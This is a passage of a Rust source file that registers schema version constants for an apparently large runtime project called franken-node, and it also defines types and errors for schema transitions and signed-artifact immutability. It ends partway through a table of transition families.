//! Centralized schema version registry.
//!
//! All protocol schema version strings are defined here to provide a single
//! point of reference during protocol evolution.  When bumping a schema version,
//! update the constant here and grep for its old value to find any hardcoded
//! references that were missed.
//!
//! **Note:** some existing modules still define their own local copies.  This
//! registry is the *authoritative* catalogue; product modules should re-export
//! from here as their schemas are centralized.

// ── Runtime & Scheduling ───────────────────────────────────────────
pub const LANE_SCHEDULER: &str = "ls-v1.0";
pub const TIME_TRAVEL: &str = "ttr-v1.1";
pub const TIME_TRAVEL_ENGINE: &str = "ttr-v1.1";
pub const CANCELLABLE_TASK: &str = "cxt-v1.0";
pub const ISOLATION_MESH: &str = "isolation-mesh-v1.0";
pub const OBLIGATION_CHANNEL: &str = "och-v1.0";
pub const REGION_TREE: &str = "region-v1.0";
pub const NVERSION_ORACLE: &str = "nvo-v1.0";
pub const OPTIMIZATION_GOVERNOR: &str = "gov-v1.0";
pub const HARDWARE_PLANNER: &str = "hwp-v1.0";
pub const INCIDENT_LAB: &str = "incident-lab-v1.0";
pub const AUTHORITY_AUDIT: &str = "aa-v1.0";
pub const SPECULATION_PROOF_EXECUTOR: &str = "speculation-proof-v1.0";
pub const EFFECT_RECEIPT: &str = "effect-receipt-v1.1";
pub const HOST_EFFECT_LEDGER: &str = "host-effect-ledger-v3.0";
pub const RUN_SENTINEL_REPORT: &str = "runtime_sentinel.run_report.v1";

// ── Control Plane ──────────────────────────────────────────────────
pub const TRANSITION_ABORT: &str = "ta-v1.0";
pub const CONTROL_LANE_POLICY: &str = "clp-v1.0";
pub const CONTROL_LANE_MAPPING: &str = "clm-v1.0";
pub const DPOR_EXPLORATION: &str = "dpor-v1.0";
pub const ROOT_POINTER_FORMAT: &str = "v1";
pub const EPOCH_TRANSITION_BARRIER: &str = "eb-v1.0";
pub const CANCELLATION_INJECTION: &str = "ci-v1.0";
pub const CANCELLATION_PROTOCOL: &str = "cp-v1.0";

// ── Connector ──────────────────────────────────────────────────────
pub const OBLIGATION_TRACKER: &str = "obl-v1.0";
pub const MIGRATION_PIPELINE: &str = "pipe-v1.0";
pub const SUPERVISION: &str = "sup-v1.0";
pub const CAPABILITY_GUARD: &str = "cap-v1.0";
pub const CAPABILITY_ARTIFACT: &str = "cart-v1.0";
pub const CLAIM_COMPILER: &str = "claim-compiler-v1.0";
pub const CONNECTOR_VERIFIER_SDK: &str = "ver-v1.0";
pub const N_VERSION_ORACLE: &str = "n-version-oracle-v1.0";
pub const TRANSPORT_FAULT_GATE: &str = "tfg-v1.0";
pub const CANCEL_INJECTION_GATE: &str = "cig-v1.0";
pub const DPOR_SCHEDULE_GATE: &str = "dsg-v1.0";
pub const SAGA: &str = "saga-v1.0";
pub const EVICTION_SAGA: &str = "es-v1.0";
pub const MIGRATION_ARTIFACT: &str = "ma-v1.0";
pub const CONNECTOR_CANCELLATION_PROTOCOL: &str = "cancel-v1.0";
pub const UNIVERSAL_VERIFIER_SDK: &str = "vsdk-v1.0";
pub const VEF_EXECUTION_RECEIPT: &str = "vef-execution-receipt-v1";
pub const VEF_POLICY_LANGUAGE: &str = "vef-policy-lang-v1";
pub const VEF_CONSTRAINT_COMPILER: &str = "vef-constraint-compiler-v1";
pub const VEF_POLICY_CONSTRAINTS: &str = "vef-policy-constraints-v1";

// ── Compatibility ─────────────────────────────────────────────────
pub const COMPAT_OPERATION_CONTRACT: &str = "compat-operation-contract-v1";
pub const COMPAT_FS_READ_FILE_ARGS: &str = "compat-fs-read-file-args-v1";
pub const COMPAT_FS_READ_FILE_RESULT: &str = "compat-fs-read-file-result-v1";
pub const COMPAT_FS_READ_FILE_ERROR: &str = "compat-fs-read-file-error-v1";
pub const COMPAT_FS_WRITE_FILE_ARGS: &str = "compat-fs-write-file-args-v1";
pub const COMPAT_FS_WRITE_FILE_RESULT: &str = "compat-fs-write-file-result-v1";
pub const COMPAT_FS_WRITE_FILE_ERROR: &str = "compat-fs-write-file-error-v1";
pub const COMPAT_HTTP_REQUEST_ARGS: &str = "compat-http-request-args-v1";
pub const COMPAT_HTTP_REQUEST_RESULT: &str = "compat-http-request-result-v1";
pub const COMPAT_HTTP_REQUEST_ERROR: &str = "compat-http-request-error-v1";
pub const COMPAT_PROCESS_ENV_ARGS: &str = "compat-process-env-args-v1";
pub const COMPAT_PROCESS_ENV_RESULT: &str = "compat-process-env-result-v1";
pub const COMPAT_PROCESS_ENV_ERROR: &str = "compat-process-env-error-v1";
pub const COMPAT_MODULE_RESOLVE_ARGS: &str = "compat-module-resolve-args-v1";
pub const COMPAT_MODULE_RESOLVE_RESULT: &str = "compat-module-resolve-result-v1";
pub const COMPAT_MODULE_RESOLVE_ERROR: &str = "compat-module-resolve-error-v1";
/// Schema for the `proof_carrying_effects` evidence block consumed by the
/// dual-oracle close-condition gate (`ops::close_condition`) and mirrored by
/// `scripts/check_oracle_close_condition.py`.
pub const L1_PROOF_CARRYING_EFFECTS: &str = "franken-node/l1-proof-carrying-effects/v1";
/// v2 of the `proof_carrying_effects` evidence block: adds mandatory
/// `receipt_chain_entries` (serialized `EffectReceiptChainEntry` array) that
/// the close-condition gate RE-DERIVES — chain integrity, per-receipt
/// validity, subjects, and counts are recomputed and cross-checked against
/// the declared summary fields, failing closed on any mismatch. v1 remains
/// the legacy declared-summary form until the real-run producer lands
/// (bd-qr5i2.2).
pub const L1_PROOF_CARRYING_EFFECTS_V2: &str = "franken-node/l1-proof-carrying-effects/v2";
/// Acceptance-invariant subject list (bd-f5b04.2.4): the canonical
/// first-tranche operations that must be BOTH lockstep/parity-GREEN AND
/// proof-carrying (a verified `EffectReceipt`) before the L1 Product Oracle
/// may report GREEN. Single authoritative list: the `api::compat_gate`
/// contract layer proves it stays derivable from
/// `FIRST_TRANCHE_OPERATION_CONTRACTS`, `ops::close_condition` enforces it
/// fail-closed, and the Python CI gate mirrors it.
pub const L1_PROOF_CARRYING_ACCEPTANCE_SUBJECTS: &[&str] = &["fs.read", "fs.write", "http.request"];
/// Schema for the `lockstep_verdict` evidence block carried by
/// `artifacts/oracle/l1_product_verdict.json` (bd-ry7d1). Produced by a REAL
/// dual-runtime lockstep-oracle run (`ops::proof_carrying_evidence`), it
/// embeds the full `runtime::nversion_oracle::DivergenceReport`; the
/// close-condition gate and the Python CI mirror RE-DERIVE the verdict from
/// the embedded report (runtimes, checks, divergences) and fail closed on
/// any declared↔derived mismatch — a declared "pass" is never trusted.
pub const L1_LOCKSTEP_VERDICT_V1: &str = "franken-node/l1-lockstep-verdict/v1";
/// Schema for the signed `/dsr` release completion receipt authenticated by
/// `ops::close_condition` and `scripts/check_oracle_close_condition.py`
/// (bd-reality-20260923-26n9r.62).
pub const DSR_RELEASE_RECEIPT_V1: &str = "franken-node/dsr-release-receipt/v1";

// ── Verifier & Evidence ────────────────────────────────────────────
pub const VERIFIER_SDK_API: &str = "1.0.0";
pub const VERIFIER_SDK_SCHEMA_TAG: &str = "vsk-v1.0";
pub const SDK_REPLAY_CAPSULE: &str = "replay-capsule-v1";
pub const VEP_REPLAY_CAPSULE: &str = "vep-replay-capsule-v2";
pub const VEF_CONSTRAINT_COMPILER_SCHEMA: &str = "vef-constraints-v1.0";
pub const VEF_CONSTRAINT_COMPILER_VERSION: &str = "1.0.0";
pub const VEF_EVIDENCE_CAPSULE: &str = "evidence-capsule-v1.0";
pub const VEF_VERIFICATION_STATE: &str = "verification-state-v1.0";
pub const VEF_PROOF_SCHEDULER: &str = "vef-proof-scheduler-v1";
pub const VEF_PROOF_GENERATOR: &str = "vef-proof-generator-v1";
pub const VEF_PROOF_GENERATOR_FORMAT: &str = "1.0.0";
pub const VEF_PROOF_VERIFIER: &str = "vef-proof-verifier-v1";
pub const VEF_PROOF_SERVICE: &str = "vef-proof-service-v1";
pub const VEF_SDK_INTEGRATION: &str = "vef-sdk-integration-v1";
pub const VEF_SDK_INTEGRATION_FORMAT: &str = "1.0.0";
pub const VEF_SDK_INTEGRATION_MIN_FORMAT: &str = "1.0.0";
pub const VEF_RECEIPT_CHAIN: &str = "vef-receipt-chain-v1";
pub const VEF_CONTROL_INTEGRATION: &str = "vef-control-integration-v1";
pub const CAPABILITY_PROOF: &str = "capability-proof-v1";
pub const CAPABILITY_RECEIPT: &str = "capability-receipt-v1";

// ── Extensions ─────────────────────────────────────────────────────
pub const CAPABILITY_ARTIFACT_CONTRACT: &str = "capability-artifact-v1.0";

// ── Claims ─────────────────────────────────────────────────────────
pub const CLAIMS_CLAIM_COMPILER: &str = "claim-compiler-v1.0";

// ── Conformance ────────────────────────────────────────────────────
pub const CONFORMANCE_SUITE_SCHEMA: &str = "cs-v1.0";
pub const CONFORMANCE_SUITE_VERSION: &str = "1.0.0";

// ── Security ───────────────────────────────────────────────────────
pub const INTENT_FIREWALL: &str = "fw-v1.0";
pub const ADVERSARY_CORPUS_RECORD: &str = "bpet-adversary-corpus-record-v1";
pub const DECISION_RECEIPT_CBOR_EXPORT: &str = "decision-receipt-cbor-v2";
pub const CRYPTO_SUITE_REGISTRY: &str = "crypto-suite-registry-v1";
pub const ZK_ATTESTATION: &str = "zka-v1.0";
pub const STAKING_GOVERNANCE: &str = "staking-v1.0";
pub const LINEAGE_TRACKER: &str = "ifl-v1.0";

// ── Registry ───────────────────────────────────────────────────────
pub const REGISTRY_STAKING_GOVERNANCE: &str = "staking-v1.0";

// ── Storage ────────────────────────────────────────────────────────
pub const STORAGE_MODEL: &str = "1.0.0";
pub const CONTENT_ADDRESSED_STORE: &str = "cas-v1.0";

// ── Supply Chain ───────────────────────────────────────────────────
pub const MANIFEST: &str = "1.0";
pub const EXTENSION_REGISTRY: &str = "ser-v2.0";
pub const MIGRATION_KIT: &str = "mke-v1.0";
pub const MODULE_RESOLUTION_GRAPH: &str = "module-resolution-graph-v1";
pub const RESOLUTION_RECEIPT: &str = "resolution-receipt-v1";

// ── Remote ─────────────────────────────────────────────────────────
pub const IDEMPOTENCY_STORE: &str = "ids-v1.0";
pub const REMOTE_EVICTION_SAGA: &str = "es-v1.0";
pub const VIRTUAL_TRANSPORT_FAULTS: &str = "vtf-v1.0";

// ── Testing ────────────────────────────────────────────────────────
pub const SCENARIO_BUILDER: &str = "sb-v1.0";
pub const VIRTUAL_TRANSPORT: &str = "vt-v1.0";
pub const LAB_RUNTIME: &str = "lab-v1.0";

// ── Tools ──────────────────────────────────────────────────────────
pub const MIGRATION_INCIDENT_DATASETS: &str = "rds-v1.0";
pub const OPERATOR_JSON_CONTRACT_REGISTRY: &str = "operator-json-contract-registry-v1.0";
pub const REPORT_OUTPUT_CONTRACT: &str = "roc-v1.0";
pub const SECURITY_TRUST_METRICS: &str = "secm-v1";
pub const BENCHMARK_SUITE_SCORING: &str = "sf-v1";
pub const BENCHMARK_SUITE_VERSION: &str = "1.0.0";
pub const BENCHMARK_METHODOLOGY: &str = "bmp-v1.0";
pub const VERIFIER_BENCHMARK_RELEASES: &str = "vbr-v1.0";
pub const SECURITY_OPS_CASE_STUDIES: &str = "csc-v1.0";
pub const FRONTIER_DEMO_GATE: &str = "demo-v1.0";
pub const EXTERNAL_REPLICATION_CLAIMS: &str = "erc-v1.0";
pub const COMPATIBILITY_CORRECTNESS_METRICS: &str = "ccm-v1.0";
pub const TRUST_ECONOMICS_DASHBOARD: &str = "ted-v1.0";
pub const MIGRATION_SPEED_FAILURE_METRICS: &str = "msf-v1.0";
pub const ENTERPRISE_GOVERNANCE: &str = "egi-v1.0";
pub const ADVERSARIAL_RESILIENCE_METRICS: &str = "arm-v1.0";
pub const MIGRATION_VALIDATION_COHORTS: &str = "mvc-v1.0";
pub const TRANSPARENT_REPORTS: &str = "tr-v1.0";
pub const PARTNER_LIGHTHOUSE_PROGRAMS: &str = "plp-v1.0";
pub const SAFE_EXTENSION_ONBOARDING: &str = "seo-v1.0";
pub const VERIFIER_TOOLKIT: &str = "vtk-v1.0";
pub const REDTEAM_EVALUATIONS: &str = "rte-v1.0";
pub const REPLAY_DETERMINISM_METRICS: &str = "rdm-v1.0";
pub const PERFORMANCE_HARDENING_METRICS: &str = "phm-v1.0";
pub const CONTAINMENT_REVOCATION_METRICS: &str = "crm-v1.0";
pub const VEF_PERF_BUDGET_GATE: &str = "1.0.0";
pub const COUNTERFACTUAL_REPLAY_ENGINE: &str = "counterfactual-v1";
pub const REPLAY_BUNDLE_POLICY: &str = "0.1.0";

// ── CLI & Operator JSON Contracts ──────────────────────────────────
pub const VERIFY_CLI_CONTRACT: &str = "3.0.0";
pub const INIT_CLI: &str = "franken-node/init-cli/v1";
pub const INIT_ERROR_CLI: &str = "franken-node/init-error-cli/v1";
pub const DOCTOR_CLI: &str = "franken-node/doctor-cli/v1";
pub const DOCTOR_WORKSPACE_PRESSURE_CLI: &str = "franken-node/doctor/workspace-pressure/v1";
pub const VERIFY_RELEASE_CLI: &str = "franken-node/verify-release-cli/v1";
pub const FLEET_ACTION_CLI: &str = "franken-node/fleet-action-cli/v1";
pub const FLEET_STATUS_CLI: &str = "franken-node/fleet-status-cli/v1";
pub const TRUST_CARD_SCHEMA: &str = "1.0.0";
pub const TRUST_LIST_CLI: &str = "franken-node/trust-list-cli/v1";
pub const TRUST_SCAN_CLI: &str = "franken-node/trust-scan-cli/v1";
pub const TRUST_CARD_LIST_CLI: &str = "franken-node/trust-card-list-cli/v1";
pub const TRUST_CARD_COMPARE_CLI: &str = "franken-node/trust-card-compare-cli/v1";
pub const TRUST_CARD_DIFF_CLI: &str = "franken-node/trust-card-diff-cli/v1";
pub const TRUST_CARD_REPUTATION_CLI: &str = "franken-node/trust-card-reputation-cli/v1";
pub const INCIDENT_BUNDLE_SCHEMA: &str = "v1";
pub const RUNTIME_EPOCH_CLI: &str = "runtime-epoch-v1";
pub const REMOTECAP_ISSUE_CLI: &str = "franken-node/remotecap-issue-cli/v1";
pub const COMPATIBILITY_DASHBOARD_V1: &str = "1.0";
pub const COMPATIBILITY_DASHBOARD_V2: &str = "franken-node/compatibility-dashboard/v2";
pub const NATIVE_REPLAY_CAPTURE_V3: &str = "franken-node/native-replay-capture/v3";
pub const NATIVE_REPLAY_CAPTURE_V4: &str = "franken-node/native-replay-capture/v4";
pub const EXTENSION_REGISTRATION_MANIFEST_V1: &str =
    "franken-node/extension-registration-manifest/v1";
pub const EXTENSION_REGISTRATION_MANIFEST_V2: &str =
    "franken-node/extension-registration-manifest/v2";
pub const NATIVE_SESSION_FORENSICS_V1: &str = "franken-node/native-session-forensics/v1";
pub const NATIVE_SESSION_FORENSICS_V2: &str = "franken-node/native-session-forensics/v2";
pub const NATIVE_SESSION_FORENSICS_V3: &str = "franken-node/native-session-forensics/v3";

// ── Verifier Economy ──────────────────────────────────────────────
// (re-states VEP_REPLAY_CAPSULE above; included for completeness of origin tracking)

// ── Utility ────────────────────────────────────────────────────────

/// Return all registered schema versions as `(name, version)` pairs.
/// Useful for diagnostics and schema validation.
pub fn all_versions() -> Vec<(&'static str, &'static str)> {
    vec![
        // Runtime & Scheduling
        ("lane_scheduler", LANE_SCHEDULER),
        ("time_travel", TIME_TRAVEL),
        ("time_travel_engine", TIME_TRAVEL_ENGINE),
        ("cancellable_task", CANCELLABLE_TASK),
        ("isolation_mesh", ISOLATION_MESH),
        ("obligation_channel", OBLIGATION_CHANNEL),
        ("region_tree", REGION_TREE),
        ("nversion_oracle", NVERSION_ORACLE),
        ("optimization_governor", OPTIMIZATION_GOVERNOR),
        ("hardware_planner", HARDWARE_PLANNER),
        ("incident_lab", INCIDENT_LAB),
        ("authority_audit", AUTHORITY_AUDIT),
        ("speculation_proof_executor", SPECULATION_PROOF_EXECUTOR),
        ("effect_receipt", EFFECT_RECEIPT),
        ("host_effect_ledger", HOST_EFFECT_LEDGER),
        ("run_sentinel_report", RUN_SENTINEL_REPORT),
        // Control Plane
        ("transition_abort", TRANSITION_ABORT),
        ("control_lane_policy", CONTROL_LANE_POLICY),
        ("control_lane_mapping", CONTROL_LANE_MAPPING),
        ("dpor_exploration", DPOR_EXPLORATION),
        ("root_pointer_format", ROOT_POINTER_FORMAT),
        ("epoch_transition_barrier", EPOCH_TRANSITION_BARRIER),
        ("cancellation_injection", CANCELLATION_INJECTION),
        ("cancellation_protocol", CANCELLATION_PROTOCOL),
        // Connector
        ("obligation_tracker", OBLIGATION_TRACKER),
        ("migration_pipeline", MIGRATION_PIPELINE),
        ("supervision", SUPERVISION),
        ("capability_guard", CAPABILITY_GUARD),
        ("capability_artifact", CAPABILITY_ARTIFACT),
        ("claim_compiler", CLAIM_COMPILER),
        ("connector_verifier_sdk", CONNECTOR_VERIFIER_SDK),
        ("n_version_oracle", N_VERSION_ORACLE),
        ("transport_fault_gate", TRANSPORT_FAULT_GATE),
        ("cancel_injection_gate", CANCEL_INJECTION_GATE),
        ("dpor_schedule_gate", DPOR_SCHEDULE_GATE),
        ("saga", SAGA),
        ("eviction_saga", EVICTION_SAGA),
        ("migration_artifact", MIGRATION_ARTIFACT),
        (
            "connector_cancellation_protocol",
            CONNECTOR_CANCELLATION_PROTOCOL,
        ),
        ("universal_verifier_sdk", UNIVERSAL_VERIFIER_SDK),
        ("vef_execution_receipt", VEF_EXECUTION_RECEIPT),
        ("vef_policy_language", VEF_POLICY_LANGUAGE),
        ("vef_constraint_compiler", VEF_CONSTRAINT_COMPILER),
        ("vef_policy_constraints", VEF_POLICY_CONSTRAINTS),
        // Compatibility
        ("compat_operation_contract", COMPAT_OPERATION_CONTRACT),
        ("compat_fs_read_file_args", COMPAT_FS_READ_FILE_ARGS),
        ("compat_fs_read_file_result", COMPAT_FS_READ_FILE_RESULT),
        ("compat_fs_read_file_error", COMPAT_FS_READ_FILE_ERROR),
        ("compat_fs_write_file_args", COMPAT_FS_WRITE_FILE_ARGS),
        ("compat_fs_write_file_result", COMPAT_FS_WRITE_FILE_RESULT),
        ("compat_fs_write_file_error", COMPAT_FS_WRITE_FILE_ERROR),
        ("compat_http_request_args", COMPAT_HTTP_REQUEST_ARGS),
        ("compat_http_request_result", COMPAT_HTTP_REQUEST_RESULT),
        ("compat_http_request_error", COMPAT_HTTP_REQUEST_ERROR),
        ("compat_process_env_args", COMPAT_PROCESS_ENV_ARGS),
        ("compat_process_env_result", COMPAT_PROCESS_ENV_RESULT),
        ("compat_process_env_error", COMPAT_PROCESS_ENV_ERROR),
        ("compat_module_resolve_args", COMPAT_MODULE_RESOLVE_ARGS),
        ("compat_module_resolve_result", COMPAT_MODULE_RESOLVE_RESULT),
        ("compat_module_resolve_error", COMPAT_MODULE_RESOLVE_ERROR),
        ("l1_proof_carrying_effects", L1_PROOF_CARRYING_EFFECTS),
        ("l1_proof_carrying_effects_v2", L1_PROOF_CARRYING_EFFECTS_V2),
        ("l1_lockstep_verdict_v1", L1_LOCKSTEP_VERDICT_V1),
        ("dsr_release_receipt_v1", DSR_RELEASE_RECEIPT_V1),
        // Verifier & Evidence
        ("verifier_sdk_api", VERIFIER_SDK_API),
        ("verifier_sdk_schema_tag", VERIFIER_SDK_SCHEMA_TAG),
        ("sdk_replay_capsule", SDK_REPLAY_CAPSULE),
        ("vep_replay_capsule", VEP_REPLAY_CAPSULE),
        (
            "vef_constraint_compiler_schema",
            VEF_CONSTRAINT_COMPILER_SCHEMA,
        ),
        (
            "vef_constraint_compiler_version",
            VEF_CONSTRAINT_COMPILER_VERSION,
        ),
        ("vef_evidence_capsule", VEF_EVIDENCE_CAPSULE),
        ("vef_verification_state", VEF_VERIFICATION_STATE),
        ("vef_proof_scheduler", VEF_PROOF_SCHEDULER),
        ("vef_proof_generator", VEF_PROOF_GENERATOR),
        ("vef_proof_generator_format", VEF_PROOF_GENERATOR_FORMAT),
        ("vef_proof_verifier", VEF_PROOF_VERIFIER),
        ("vef_proof_service", VEF_PROOF_SERVICE),
        ("vef_sdk_integration", VEF_SDK_INTEGRATION),
        ("vef_sdk_integration_format", VEF_SDK_INTEGRATION_FORMAT),
        (
            "vef_sdk_integration_min_format",
            VEF_SDK_INTEGRATION_MIN_FORMAT,
        ),
        ("vef_receipt_chain", VEF_RECEIPT_CHAIN),
        ("vef_control_integration", VEF_CONTROL_INTEGRATION),
        ("capability_proof", CAPABILITY_PROOF),
        ("capability_receipt", CAPABILITY_RECEIPT),
        // Extensions
        ("capability_artifact_contract", CAPABILITY_ARTIFACT_CONTRACT),
        // Claims
        ("claims_claim_compiler", CLAIMS_CLAIM_COMPILER),
        // Conformance
        ("conformance_suite_schema", CONFORMANCE_SUITE_SCHEMA),
        ("conformance_suite_version", CONFORMANCE_SUITE_VERSION),
        // Security
        ("intent_firewall", INTENT_FIREWALL),
        ("adversary_corpus_record", ADVERSARY_CORPUS_RECORD),
        ("decision_receipt_cbor_export", DECISION_RECEIPT_CBOR_EXPORT),
        ("crypto_suite_registry", CRYPTO_SUITE_REGISTRY),
        ("zk_attestation", ZK_ATTESTATION),
        ("staking_governance", STAKING_GOVERNANCE),
        ("lineage_tracker", LINEAGE_TRACKER),
        // Registry
        ("registry_staking_governance", REGISTRY_STAKING_GOVERNANCE),
        // Storage
        ("storage_model", STORAGE_MODEL),
        ("content_addressed_store", CONTENT_ADDRESSED_STORE),
        // Supply Chain
        ("manifest", MANIFEST),
        ("extension_registry", EXTENSION_REGISTRY),
        ("migration_kit", MIGRATION_KIT),
        ("module_resolution_graph", MODULE_RESOLUTION_GRAPH),
        ("resolution_receipt", RESOLUTION_RECEIPT),
        // Remote
        ("idempotency_store", IDEMPOTENCY_STORE),
        ("remote_eviction_saga", REMOTE_EVICTION_SAGA),
        ("virtual_transport_faults", VIRTUAL_TRANSPORT_FAULTS),
        // Testing
        ("scenario_builder", SCENARIO_BUILDER),
        ("virtual_transport", VIRTUAL_TRANSPORT),
        ("lab_runtime", LAB_RUNTIME),
        // Tools
        ("migration_incident_datasets", MIGRATION_INCIDENT_DATASETS),
        (
            "operator_json_contract_registry",
            OPERATOR_JSON_CONTRACT_REGISTRY,
        ),
        ("report_output_contract", REPORT_OUTPUT_CONTRACT),
        ("security_trust_metrics", SECURITY_TRUST_METRICS),
        ("benchmark_suite_scoring", BENCHMARK_SUITE_SCORING),
        ("benchmark_suite_version", BENCHMARK_SUITE_VERSION),
        ("benchmark_methodology", BENCHMARK_METHODOLOGY),
        ("verifier_benchmark_releases", VERIFIER_BENCHMARK_RELEASES),
        ("security_ops_case_studies", SECURITY_OPS_CASE_STUDIES),
        ("frontier_demo_gate", FRONTIER_DEMO_GATE),
        ("external_replication_claims", EXTERNAL_REPLICATION_CLAIMS),
        (
            "compatibility_correctness_metrics",
            COMPATIBILITY_CORRECTNESS_METRICS,
        ),
        ("trust_economics_dashboard", TRUST_ECONOMICS_DASHBOARD),
        (
            "migration_speed_failure_metrics",
            MIGRATION_SPEED_FAILURE_METRICS,
        ),
        ("enterprise_governance", ENTERPRISE_GOVERNANCE),
        (
            "adversarial_resilience_metrics",
            ADVERSARIAL_RESILIENCE_METRICS,
        ),
        ("migration_validation_cohorts", MIGRATION_VALIDATION_COHORTS),
        ("transparent_reports", TRANSPARENT_REPORTS),
        ("partner_lighthouse_programs", PARTNER_LIGHTHOUSE_PROGRAMS),
        ("safe_extension_onboarding", SAFE_EXTENSION_ONBOARDING),
        ("verifier_toolkit", VERIFIER_TOOLKIT),
        ("redteam_evaluations", REDTEAM_EVALUATIONS),
        ("replay_determinism_metrics", REPLAY_DETERMINISM_METRICS),
        (
            "performance_hardening_metrics",
            PERFORMANCE_HARDENING_METRICS,
        ),
        (
            "containment_revocation_metrics",
            CONTAINMENT_REVOCATION_METRICS,
        ),
        ("vef_perf_budget_gate", VEF_PERF_BUDGET_GATE),
        ("counterfactual_replay_engine", COUNTERFACTUAL_REPLAY_ENGINE),
        ("replay_bundle_policy", REPLAY_BUNDLE_POLICY),
        // CLI & Operator JSON Contracts
        ("verify_cli_contract", VERIFY_CLI_CONTRACT),
        ("init_cli", INIT_CLI),
        ("init_error_cli", INIT_ERROR_CLI),
        ("doctor_cli", DOCTOR_CLI),
        (
            "doctor_workspace_pressure_cli",
            DOCTOR_WORKSPACE_PRESSURE_CLI,
        ),
        ("verify_release_cli", VERIFY_RELEASE_CLI),
        ("fleet_action_cli", FLEET_ACTION_CLI),
        ("fleet_status_cli", FLEET_STATUS_CLI),
        ("trust_card_schema", TRUST_CARD_SCHEMA),
        ("trust_list_cli", TRUST_LIST_CLI),
        ("trust_scan_cli", TRUST_SCAN_CLI),
        ("trust_card_list_cli", TRUST_CARD_LIST_CLI),
        ("trust_card_compare_cli", TRUST_CARD_COMPARE_CLI),
        ("trust_card_diff_cli", TRUST_CARD_DIFF_CLI),
        ("trust_card_reputation_cli", TRUST_CARD_REPUTATION_CLI),
        ("incident_bundle_schema", INCIDENT_BUNDLE_SCHEMA),
        ("runtime_epoch_cli", RUNTIME_EPOCH_CLI),
        ("remotecap_issue_cli", REMOTECAP_ISSUE_CLI),
        ("compatibility_dashboard_v1", COMPATIBILITY_DASHBOARD_V1),
        ("compatibility_dashboard_v2", COMPATIBILITY_DASHBOARD_V2),
        ("native_replay_capture_v3", NATIVE_REPLAY_CAPTURE_V3),
        ("native_replay_capture_v4", NATIVE_REPLAY_CAPTURE_V4),
        (
            "extension_registration_manifest_v1",
            EXTENSION_REGISTRATION_MANIFEST_V1,
        ),
        (
            "extension_registration_manifest_v2",
            EXTENSION_REGISTRATION_MANIFEST_V2,
        ),
        ("native_session_forensics_v1", NATIVE_SESSION_FORENSICS_V1),
        ("native_session_forensics_v2", NATIVE_SESSION_FORENSICS_V2),
        ("native_session_forensics_v3", NATIVE_SESSION_FORENSICS_V3),
    ]
}

// ── Explicit Supported Schema Transitions ──────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "snake_case")]
pub enum TransitionDirection {
    Upgrade,
    Downgrade,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "snake_case")]
pub enum SignaturePreservation {
    UnsignedEnvelope,
    DetachedOriginalBytesPreserved,
    ImmutableSignedBytes,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
pub struct SchemaTransitionRule {
    pub family: &'static str,
    pub from_version: &'static str,
    pub to_version: &'static str,
    pub direction: TransitionDirection,
    pub lossless: bool,
    pub signature_preservation: SignaturePreservation,
    pub owner_module: &'static str,
    pub reader_surfaces: &'static [&'static str],
    pub notes: &'static str,
}

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[serde(tag = "code", rename_all = "snake_case")]
pub enum SchemaTransitionError {
    NotAnObject,
    AbsentSchemaVersion,
    UnknownFamily {
        family: String,
    },
    UnknownSchemaVersion {
        family: String,
        version: String,
    },
    UnsupportedTransition {
        family: String,
        from_version: String,
        to_version: String,
    },
    LossyConversionRejected {
        family: String,
        from_version: String,
        to_version: String,
        non_empty_fields: Vec<String>,
    },
    SignedArtifactMutationForbidden {
        family: String,
        version: String,
    },
    MalformedPayload {
        reason: String,
    },
}

impl std::fmt::Display for SchemaTransitionError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::NotAnObject => write!(
                f,
                "schema transition input must be a versioned JSON object (bare arrays and primitives are rejected)"
            ),
            Self::AbsentSchemaVersion => {
                write!(f, "payload is missing a non-empty string `schema_version`")
            }
            Self::UnknownFamily { family } => {
                write!(f, "unknown schema transition family `{family}`")
            }
            Self::UnknownSchemaVersion { family, version } => {
                write!(
                    f,
                    "unknown schema version `{version}` for family `{family}`"
                )
            }
            Self::UnsupportedTransition {
                family,
                from_version,
                to_version,
            } => write!(
                f,
                "unsupported schema transition for `{family}`: `{from_version}` -> `{to_version}`"
            ),
            Self::LossyConversionRejected {
                family,
                from_version,
                to_version,
                non_empty_fields,
            } => write!(
                f,
                "lossy schema conversion rejected for `{family}` (`{from_version}` -> `{to_version}`): populated fields {non_empty_fields:?}"
            ),
            Self::SignedArtifactMutationForbidden { family, version } => write!(
                f,
                "signed artifact `{family}` (`{version}`) cannot be mutated in place; use project_signed_artifact_preserving_bytes"
            ),
            Self::MalformedPayload { reason } => write!(f, "malformed payload: {reason}"),
        }
    }
}

impl std::error::Error for SchemaTransitionError {}

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct TransitionedSignedArtifact {
    pub family: String,
    pub original_schema_version: String,
    pub target_schema_version: String,
    pub original_canonical_bytes: Vec<u8>,
    pub original_bytes_sha256: String,
    pub projected_view: serde_json::Value,
}

const SIGNED_IMMUTABLE_FAMILIES: &[(&str, &[&str])] = &[
    ("trust_card", &[TRUST_CARD_SCHEMA]),
    ("incident_bundle", &[INCIDENT_BUNDLE_SCHEMA]),
    ("resolution_receipt", &[RESOLUTION_RECEIPT]),
    ("dsr_release_receipt", &[DSR_RELEASE_RECEIPT_V1]),
];

const TRANSITION_FAMILIES: &[(&str, &[&str])] = &[
    (
        "l1_proof_carrying_effects",
        &[L1_PROOF_CARRYING_EFFECTS, L1_PROOF_CARRYING_EFFECTS_V2],
    ),
    (
        "native_replay_capture",
        &[NATIVE_REPLAY_CAPTURE_V3, NATIVE_REPLAY_CAPTURE_V4],
    ),
    (
        "extension_registration_manifest",
        &[
            EXTENSION_REGISTRATION_MANIFEST_V1,
            EXTENSION_REGISTRATION_MANIFEST_V2,
        ],
    ),
    (
        "native_session_forensics",
        &[
            NATIVE_SESSION_FORENSICS_V1,
            NATIVE_SESSION_FORENSICS_V2,
            NATIVE_SESSION_FORENSICS_V3,
        ],
    ),
    (
        "compatibility_dashboard",
        &[COMPATIBILITY_DASHBOARD_V1, COMPATIBILITY_DASHBOARD_V2],
    ),
    ("trust_list_cli", &[TRUST_LIST_CLI]),
    ("trust_scan_cli", &[TRUST_SCAN_CLI]),
    ("trust_card_list_cli", &[TRUST_CARD_LIST_CLI]),
